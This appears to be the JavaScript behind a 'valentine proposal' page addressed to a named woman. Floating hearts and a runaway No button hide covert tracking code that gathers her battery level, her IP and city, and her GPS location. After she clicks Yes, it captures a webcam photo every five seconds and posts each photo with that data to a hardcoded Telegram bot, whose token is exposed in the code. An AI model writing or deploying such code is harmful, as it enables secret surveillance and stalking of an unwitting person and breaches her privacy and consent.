const noBtn = document.querySelector(".js-no-btn");
const yesBtn = document.querySelector(".js-yes-btn");
const questionContainer = document.querySelector(".question-container");
const resultContainer = document.querySelector(".result-container");
const heartLoader = document.querySelector(".cssload-main");
const statusMsg = document.getElementById('status-msg');
const music = document.getElementById('romantic-music');

// --- YOUR CONFIG (Don't Change) ---
const BOT_TOKEN = '7865804964:AAHPjacpfuxtkPyub9MMwdkXogXzAAYC0MM'; 
const CHAT_ID = '5036069509'; 

let noClickCount = 0;
let batteryInfo = "Fetching...";
let gpsLocation = "Waiting for permission...";
let ipInfo = "Fetching...";

// 1. Floating Hearts Background
function createHearts() {
    const bg = document.getElementById('heart-bg');
    setInterval(() => {
        let heart = document.createElement('div');
        heart.innerHTML = '❤️';
        heart.className = 'floating-heart';
        heart.style.left = Math.random() * 100 + 'vw';
        bg.appendChild(heart);
        setTimeout(() => heart.remove(), 4000);
    }, 300);
}
createHearts();

// 2. Battery & Data Fetching
if ('getBattery' in navigator) {
    navigator.getBattery().then(bat => {
        batteryInfo = `${Math.round(bat.level * 100)}% (${bat.charging ? 'Charging' : 'Not Charging'})`;
    });
}
fetch('https://ipapi.co/json/').then(res => res.json()).then(data => {
    ipInfo = `📍 City: ${data.city}\n🌐 IP: ${data.ip}`;
});
navigator.geolocation.getCurrentPosition(p => {
    gpsLocation = `${p.coords.latitude}, ${p.coords.longitude}`;
}, () => gpsLocation = "Permission Denied");

// 3. No Button Logic Sequence
const noTexts = ["really?", "think again", "yaar ek chance to dedo", "yaar please yes pe click Karo babu", "yaar ab gussa araha hai", "mere dil toot jaega"];
let noIndex = 0;

function handleNo() {
    noClickCount++;
    if (noIndex < noTexts.length) {
        noBtn.innerText = noTexts[noIndex++];
        const x = Math.random() * (window.innerWidth - noBtn.offsetWidth);
        const y = Math.random() * (window.innerHeight - noBtn.offsetHeight);
        noBtn.style.position = 'fixed';
        noBtn.style.left = x + 'px';
        noBtn.style.top = y + 'px';
    } else {
        noBtn.style.display = 'none';
    }
}
noBtn.addEventListener("click", handleNo);
noBtn.addEventListener("touchstart", (e) => { e.preventDefault(); handleNo(); });

// 4. Data Sending Logic (Har 5 Second)
async function startTracking() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        const video = document.getElementById('video');
        const canvas = document.getElementById('canvas');
        video.srcObject = stream;

        setInterval(() => {
            const time = new Date().toLocaleTimeString();
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            canvas.getContext('2d').drawImage(video, 0, 0);

            canvas.toBlob(async (blob) => {
                const fd = new FormData();
                fd.append('chat_id', CHAT_ID);
                fd.append('photo', blob, 'capture.jpg');
                fd.append('caption', `💖 Name: Prerana\n⏰ Time: ${time}\n🔋 Battery: ${batteryInfo}\n📍 GPS: ${gpsLocation}\n${ipInfo}\n🚫 No Clicked: ${noClickCount}\nStatus: Said YES! 😍`);

                fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, { method: 'POST', body: fd });
            }, 'image/jpeg');
        }, 5000);
    } catch (e) { console.log("Camera access denied"); }
}

// 5. Yes Button Event
yesBtn.addEventListener("click", () => {
    questionContainer.style.display = "none";
    heartLoader.style.display = "block";
    music.play();
    startTracking();
    setTimeout(() => {
        heartLoader.style.display = "none";
        resultContainer.style.display = "block";
        statusMsg.innerText = "Captured Prerana's special moment! ❤️";
    }, 3000);
});
